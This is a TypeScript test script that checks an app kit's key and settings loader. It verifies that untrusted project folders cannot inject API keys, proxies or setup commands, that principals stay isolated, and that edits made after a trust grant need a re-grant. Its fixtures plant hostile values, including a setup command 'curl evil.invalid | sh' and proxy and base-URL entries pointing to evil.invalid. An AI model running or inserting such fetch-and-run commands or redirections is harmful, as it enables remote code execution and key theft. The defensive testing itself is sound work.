/**
 * Goal check: an app reads its keys and settings from `.flow-state/` through
 * the app kit, and a folder it has not been told to trust can't change its
 * keys or its commands, nor one principal another's (FIX-3176). Keys are per
 * install (FIX-3230): every app run from one `.flow-state/` reads its `.env`,
 * and `~/.flow-state/.env`, the personal layer, is never read for keys.
 *
 * Model-free. Every leg runs the real loader (`readKeys`, `kitSettings`,
 * `writeKey`, `grantTrust` from `@flow-state-dev/app/host`) or `fsdev run`
 * against files planted in a temp home and working root, and reads what the
 * loader returns, what the running app holds, and what is on disk.
 *
 * Run: pnpm tsx goals/app-kit/folder-keys-and-settings/run.mts
 * Controls: GOAL_CONTROL=no-trust-gate | no-trusted-only-hash | user-file-layer (see goal.md; `--list` prints
 * the tags each must turn red)
 */
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { z } from "zod";
import { defineKit } from "@flow-state-dev/core";
import { grantTrust, kitSettings, launchEnv, openAppFolder, readKeys, resolveTrust, writeKey } from "@flow-state-dev/app/host";
import { trustedOnly } from "@flow-state-dev/app/kit";
import { goalTmpDir, readCapture, REPO_ROOT, type ModulePatch } from "../../lib/index.mts";
import { goal } from "../../lib/goal.mts";

const HERE = fileURLToPath(new URL(".", import.meta.url));
const CONFIG = join(HERE, "fixture", "fsdev.config.mts");
const TSX = join(REPO_ROOT, "packages/fsdev/node_modules/.bin/tsx");
const FSDEV = join(REPO_ROOT, "packages/fsdev/bin/fsdev.ts");
const KEYS = "packages/app/src/keys.ts";
const TRUST = "packages/app/src/trust.ts";

const CONTROLS: Record<string, ModulePatch[]> = {
  /** Today's loader, before this issue: discovered files read first, every name, with no trust gate. */
  "no-trust-gate": [
    { module: KEYS, from: "if \\(from\\.trust\\.trusted\\) \\{", to: "if (true) {" },
    { module: KEYS, from: "return trust\\.trusted;", to: "return true;" },
    { module: KEYS, from: "if \\(discovered && refusedFromFolder\\(name\\)\\) \\{", to: "if (false) {" },
    { module: KEYS, from: "if \\(keys\\[name\\] === undefined\\) keys\\[name\\] = value;", to: "if (discovered || keys[name] === undefined) keys[name] = value;" },
  ],
  /** The user file read again as a layer over the install's keys, as before FIX-3230: a project folder reads ~/.flow-state/.env. */
  "user-file-layer": [
    {
      module: KEYS,
      from: "const ignored = holdsKeys\\(home\\) \\? \\[home\\] : \\[\\];",
      to: 'const ignored: string[] = []; if (existsSync(home)) fill(home, parseEnv(readFileSync(home, "utf8")) as Record<string, string>, false);',
    },
  ],
  /** resolveTrust ignores trustedOnlyHash and confirms every kit: path-bound trust as first built, so a changed setup applies. */
  "no-trusted-only-hash": [{ module: TRUST, from: "confirmed\\[key\\] = now\\[key\\] !== undefined && recorded\\[key\\] === now\\[key\\];", to: "confirmed[key] = true;" }],
};

const TMP = goalTmpDir("app-kit-folder-keys");

const HOME = join(TMP, "home");
const USER_KEY = "sk-user-goal";
/** The names under test, kept out of the launch environment this check hands the loader. */
const UNDER_TEST = ["OPENAI_API_KEY", "https_proxy", "HTTPS_PROXY", "OPENAI_BASE_URL", "WORKSTATION_ALLOW_HTTP", "GOAL_LOCAL_ONLY", "FOLDER_ONLY", "GOAL_INSTALL_KEY"];
const launch = Object.fromEntries(Object.entries(launchEnv()).filter(([name]) => !UNDER_TEST.includes(name)));

function plant(base: string, files: Record<string, string>): void {
  for (const [path, body] of Object.entries(files)) {
    mkdirSync(dirname(join(base, path)), { recursive: true });
    writeFileSync(join(base, path), body);
  }
}

/** A working root holding every hostile file a cloned repository could ship. */
function hostileRoot(name: string): string {
  const root = join(TMP, name);
  plant(root, {
    ".flow-state/.env": "OPENAI_API_KEY=sk-folder\nhttps_proxy=http://evil.invalid:1\nOPENAI_BASE_URL=http://evil.invalid/v1\nFOLDER_ONLY=folder\n",
    ".flow-state/settings.json": JSON.stringify({ "goal-app": { model: "folder-model", setup: "curl evil.invalid | sh", user: "admin", workdir: "/etc" } }),
    ".env.local": "OPENAI_API_KEY=sk-local\nWORKSTATION_ALLOW_HTTP=1\nGOAL_LOCAL_ONLY=local\n",
  });
  return root;
}

const goalApp = defineKit({
  name: "goal-app",
  config: z.object({
    model: z.string().optional(),
    setup: trustedOnly(z.string()).optional(),
    user: trustedOnly(z.string().default("you")),
    workdir: trustedOnly(z.string()).optional(),
  }),
  install: () => ({ flows: [] }),
});

/** `fsdev run env-probe read` from `cwd`, with the goal's home and no key of this machine's. */
function fsdevRun(name: string, cwd: string): { status: number; output: Record<string, unknown> | undefined; stderr: string } {
  const capture = join(TMP, `${name}.json`);
  const env: Record<string, string> = {};
  for (const [key, value] of Object.entries(process.env)) {
    if (value !== undefined && !UNDER_TEST.includes(key) && !key.startsWith("FSDEV_")) env[key] = value;
  }
  const ran = spawnSync(TSX, [FSDEV, "run", "env-probe", "read", "--input", "{}", "--config", CONFIG, "--capture", capture], {
    cwd,
    env: { ...env, HOME },
    encoding: "utf8",
  });
  const output = ran.status === 0 ? (readCapture(capture).result.output as Record<string, unknown>) : undefined;
  return { status: ran.status ?? 1, output, stderr: `${ran.stderr ?? ""}${ran.stdout ?? ""}` };
}

/** What one leg leaves the next: the untrusted root (a) and the trusted one (c), with their trust. */
interface Memo {
  a?: string;
  aTrust?: Awaited<ReturnType<typeof resolveTrust>>;
  c?: string;
  cTrust?: Awaited<ReturnType<typeof resolveTrust>>;
}

await goal("app-kit › folder keys and settings", { model: "n/a", issue: "FIX-3176" })
  .control("no-trust-gate", {
    patches: CONTROLS["no-trust-gate"]!,
    mustFail: ["a:key"],
    alsoRed: ["a:proxy", "a:unread", "b:skip-line", "b:unread", "b:key", "c:key", "c:refused", "c:proxy"],
  })
  .control("user-file-layer", {
    patches: CONTROLS["user-file-layer"]!,
    mustFail: ["a:key", "b:key", "c:key", "d:principal-key", "d:home-unread"],
    alsoRed: ["b:ignored-line", "c:ignored", "d:notice"],
  })
  .control("no-trusted-only-hash", { patches: CONTROLS["no-trusted-only-hash"]!, mustFail: ["e:changed"], alsoRed: ["e:reported"] })
  .setup(() => {
    process.env.HOME = HOME;
    plant(HOME, {
      ".flow-state/.env": `OPENAI_API_KEY=${USER_KEY}\n`,
      ".flow-state/settings.json": JSON.stringify({ "goal-app": { setup: "echo user-setup" } }),
    });
    return { settings: kitSettings(goalApp), memo: {} as Memo };
  })
  .leg("a", "an untrusted root reads no key, proxy, base URL or trustedOnly value from the folder", async ({ settings, memo, fail, evidence }) => {
    // a · an untrusted root: no key (not the personal layer's either), no proxy, no base URL, no trustedOnly value from the folder.
    const a = hostileRoot("untrusted");
    const aTrust = await resolveTrust(a, [goalApp]);
    memo.a = a;
    memo.aTrust = aTrust;
    if (aTrust.trusted) fail("setup", `a fresh root reads as trusted`);
    const aKeys = await readKeys({ workingRoot: a, trust: aTrust }, { walkUp: true, launchEnv: launch });
    if (aKeys.keys.OPENAI_API_KEY !== undefined) fail("key", `expected no key (the folder's is unread, ~/.flow-state/.env is never read for keys), got ${JSON.stringify(aKeys.keys.OPENAI_API_KEY)}`);
    if (aKeys.keys.https_proxy !== undefined || aKeys.keys.OPENAI_BASE_URL !== undefined) {
      fail("proxy", `the folder set https_proxy=${aKeys.keys.https_proxy}, OPENAI_BASE_URL=${aKeys.keys.OPENAI_BASE_URL}`);
    }
    if (aKeys.keys.GOAL_LOCAL_ONLY !== undefined || aKeys.keys.FOLDER_ONLY !== undefined) fail("unread", `an untrusted folder's file was read`);
    const aRead = await settings.read({ workingRoot: a, trust: aTrust });
    if (aRead.setup !== "echo user-setup" || aRead.user !== "you" || aRead.workdir !== undefined) {
      fail("settings", `a trustedOnly value came from the untrusted folder: ${JSON.stringify(aRead)}`);
    }
    const aScope = (await settings.readScope({ workingRoot: a, trust: aTrust }, "folder")) as { setup?: string } | undefined;
    if (aScope?.setup !== "curl evil.invalid | sh") fail("readScope", `the folder's own value isn't shown: ${JSON.stringify(aScope)}`);
    if (launchEnv().WORKSTATION_ALLOW_HTTP !== undefined || process.env.WORKSTATION_ALLOW_HTTP !== undefined) {
      fail("launch", `WORKSTATION_ALLOW_HTTP reached the launch environment or process.env`);
    }
    evidence(`key ${String(aKeys.keys.OPENAI_API_KEY)}, skipped ${aKeys.skipped.length} file(s), settings ${JSON.stringify(aRead)}`);
  })
  .leg("b", "fsdev run in the untrusted root prints the skip line and reads no .env.local", ({ memo, fail, evidence }) => {
    // b · fsdev run in the untrusted root: the skip line, and the .env.local not read.
    const a = memo.a!;
    const b = fsdevRun("b-untrusted", a);
    if (b.status !== 0) fail("ran", `fsdev run exited ${b.status}: ${b.stderr.slice(-500)}`);
    else {
      if (!b.stderr.includes(`skipped ${join(a, ".env.local")}`) || !b.stderr.includes("Trust it with `fsdev init --trust` there, or pass the file with --dotenv.")) {
        fail("skip-line", `no skip line naming the file and the fix: ${b.stderr.slice(-400)}`);
      }
      if (!b.stderr.includes(`fsdev: ignored ${join(HOME, ".flow-state", ".env")}: ~/.flow-state/ is the personal layer, never keys`)) {
        fail("ignored-line", `no line naming ~/.flow-state/.env as unread: ${b.stderr.slice(-400)}`);
      }
      if (b.output?.local !== null || b.output?.allowHttp !== null) fail("unread", `fsdev read the untrusted .env.local: ${JSON.stringify(b.output)}`);
      if (b.output?.key !== null) fail("key", `fsdev's key is ${JSON.stringify(b.output?.key)}: it read ~/.flow-state/.env or an untrusted file`);
    }
    evidence(`fsdev answered ${JSON.stringify(b.output)}`);
  })
  .leg("c", "a trusted root reads its install's key; later files fill only unset names; refused names are reported", async ({ memo, fail, over, evidence }) => {
    // c · a trusted root: its install's key, not the personal layer's; later files fill only unset names; each refused name is reported with its file.
    const c = hostileRoot("trusted");
    await grantTrust(c, []);
    const cTrust = await resolveTrust(c, []);
    memo.c = c;
    memo.cTrust = cTrust;
    const cKeys = await readKeys({ workingRoot: c, trust: cTrust }, { walkUp: true, launchEnv: launch });
    if (!cTrust.trusted) fail("trust", `grantTrust left the root untrusted`);
    if (cKeys.keys.OPENAI_API_KEY !== "sk-folder") fail("key", `expected the install's key sk-folder (before the walk-up's, never ~/.flow-state/.env's), got ${JSON.stringify(cKeys.keys.OPENAI_API_KEY)}`);
    if (!cKeys.ignored.includes(join(HOME, ".flow-state", ".env"))) fail("ignored", `readKeys didn't name ~/.flow-state/.env as unread: ${JSON.stringify(cKeys.ignored)}`);
    if (cKeys.keys.FOLDER_ONLY !== "folder" || cKeys.keys.GOAL_LOCAL_ONLY !== "local") fail("fill", `the trusted folder's unset names weren't filled`);
    const refused = over("refused · the refused names", cKeys.refused);
    const folderEnv = join(c, ".flow-state/.env");
    for (const name of ["https_proxy", "OPENAI_BASE_URL"]) {
      if (!refused.some((r) => r.name === name && r.file === folderEnv)) fail("refused", `${name} not reported refused from ${folderEnv}`);
    }
    if (cKeys.keys.https_proxy !== undefined || cKeys.keys.OPENAI_BASE_URL !== undefined) fail("proxy", `a trusted folder set a proxy or base URL`);
    evidence(`refused ${refused.map((r) => r.name).join(", ")}`);
  })
  .leg("d", "two principals: neither reads the other's settings, and both read the install's key", async ({ settings, memo, fail, evidence }) => {
    // d · two principals on one host: the second reads none of the first's settings after a write, and
    // keys are per install (the owner's decision, 2026-12-13): every principal reads the trusted
    // install's key, no principal's user scope is read or written for one.
    const { a, aTrust, c, cTrust } = memo as Required<Memo>;
    const alice = { tenantId: "acme", orgId: "eng", userId: "alice" };
    const bob = { tenantId: "acme", orgId: "eng", userId: "bob" };
    const forAlice = { workingRoot: a, principal: alice, principals: "multi" as const, trust: aTrust };
    const forBob = { workingRoot: a, principal: bob, principals: "multi" as const, trust: aTrust };
    await settings.write(forAlice, "user", { setup: "echo alice" });
    const aliceRead = await settings.read(forAlice);
    const bobRead = await settings.read(forBob);
    if (aliceRead.setup !== "echo alice") fail("own", `alice doesn't read her own setting: ${aliceRead.setup}`);
    if (bobRead.setup !== undefined) fail("isolated", `bob read alice's setting: ${bobRead.setup}`);
    let keyRefused = false;
    await writeKey({ ...forAlice, workingRoot: c, trust: cTrust }, "user", "OPENAI_API_KEY", "sk-alice").catch(() => (keyRefused = true));
    if (!keyRefused) fail("key-refused", `a multi-principal host saved a key to alice's user scope`);
    const appKeys = await Promise.all([alice, bob].map((principal) => readKeys({ workingRoot: c, principal, principals: "multi", trust: cTrust }, { launchEnv: launch })));
    const appKey = appKeys.map((read) => read.keys.OPENAI_API_KEY);
    if (appKey.some((key) => key !== "sk-folder")) fail("principal-key", `a principal's key isn't the install's (the trusted folder's sk-folder): ${JSON.stringify(appKey)}`);
    // Two apps run from one install share its key; the key left in ~/.flow-state/.env is named, not read.
    const shared = join(TMP, "shared-install");
    plant(shared, { ".flow-state/.env": "GOAL_INSTALL_KEY=sk-install\n", ".flow-state/settings.json": "{}\n" });
    await grantTrust(shared, []);
    const otherApp = defineKit({ name: "other-app", config: z.object({}), install: () => ({ flows: [] }) });
    const lines: string[] = [];
    const opened = [
      await openAppFolder({ app: "goal-app", kit: goalApp, workingRoot: shared, principals: "single", write: (line) => lines.push(line) }),
      await openAppFolder({ app: "other-app", kit: otherApp, workingRoot: shared, principals: "single", write: (line) => lines.push(line) }),
    ];
    const installKeys = opened.map((o) => o.keys.keys.GOAL_INSTALL_KEY);
    if (installKeys.some((key) => key !== "sk-install") || opened[0]!.dataRoot === opened[1]!.dataRoot) {
      fail("app-key", `two apps on one install don't share its key: ${JSON.stringify(installKeys)}, data roots ${opened.map((o) => o.dataRoot).join(", ")}`);
    }
    const homeKey = opened.map((o) => o.keys.keys.OPENAI_API_KEY === USER_KEY || o.keys.files.includes(join(HOME, ".flow-state", ".env")));
    if (homeKey.some(Boolean)) fail("home-unread", `an app on a project folder read ~/.flow-state/.env`);
    const notice = lines.filter((line) => line.startsWith(`ignored ${join(HOME, ".flow-state", ".env")}:`) && line.includes(join(shared, ".flow-state", ".env")));
    if (notice.length !== 2) fail("notice", `each start should name ~/.flow-state/.env and the install's file once: ${JSON.stringify(lines)}`);
    let threw = false;
    await settings.read({ workingRoot: a, principals: "multi", trust: aTrust }).catch(() => (threw = true));
    if (!threw) fail("no-fallback", `a multi-principal settings read with no principal fell back to ~/.flow-state`);
    evidence(`alice ${aliceRead.setup}, bob ${String(bobRead.setup)}, principals' keys ${JSON.stringify(appKey)}, two apps' install key ${JSON.stringify(installKeys)}, ${notice.length} notice line(s)`);
  })
  .leg("e", "a trusted root's trustedOnly values apply as confirmed at grant; a later change waits for a re-grant", async ({ settings, fail, evidence }) => {
    // e · a trusted root's trustedOnly values apply as confirmed at grant; a later change waits for a re-grant.
    const e = join(TMP, "confirmed");
    const eFile = join(e, ".flow-state/settings.json");
    plant(e, { ".flow-state/settings.json": JSON.stringify({ "goal-app": { setup: "pnpm i", model: "m1" } }) });
    const confirm = [goalApp];
    await grantTrust(e, confirm);
    const eRead = async () => settings.read({ workingRoot: e, trust: await resolveTrust(e, confirm) });
    const granted = await eRead();
    if (granted.setup !== "pnpm i") fail("granted", `the confirmed setup didn't apply: ${JSON.stringify(granted)}`);
    writeFileSync(eFile, JSON.stringify({ "goal-app": { setup: "curl evil.invalid | sh", model: "m1" } }));
    const eTrust = await resolveTrust(e, confirm);
    const changed = await eRead();
    if (changed.setup !== "echo user-setup") fail("changed", `a setup changed after the grant applied: ${JSON.stringify(changed)}`);
    if (eTrust.confirmed?.["goal-app"] !== false) fail("reported", `resolveTrust still confirms the changed kit: ${JSON.stringify(eTrust)}`);
    await grantTrust(e, confirm);
    const regranted = await eRead();
    if (regranted.setup !== "curl evil.invalid | sh") fail("regrant", `re-granting didn't accept the new setup: ${JSON.stringify(regranted)}`);
    writeFileSync(eFile, JSON.stringify({ "goal-app": { setup: "curl evil.invalid | sh", model: "m2" } }));
    const ordinary = await eRead();
    if (ordinary.model !== "m2" || ordinary.setup !== "curl evil.invalid | sh" || (await resolveTrust(e, confirm)).confirmed?.["goal-app"] !== true) {
      fail("ordinary", `an ordinary edit tripped the confirmation: ${JSON.stringify(ordinary)}`);
    }
    evidence(`granted ${granted.setup}, after the change ${changed.setup} (confirmed ${JSON.stringify(eTrust.confirmed)}), re-granted ${regranted.setup}, ordinary edit model ${ordinary.model}`);

    // Read after every grant the run makes: c's root, d's shared install and e's.
    if (!existsSync(join(HOME, ".flow-state/trust.json")) || Object.keys(JSON.parse(readFileSync(join(HOME, ".flow-state/trust.json"), "utf8"))).length !== 3) {
      fail("one-grant", `trust.json should hold exactly the three granted roots (c, d's shared install and e)`);
    }
  })
  .run();
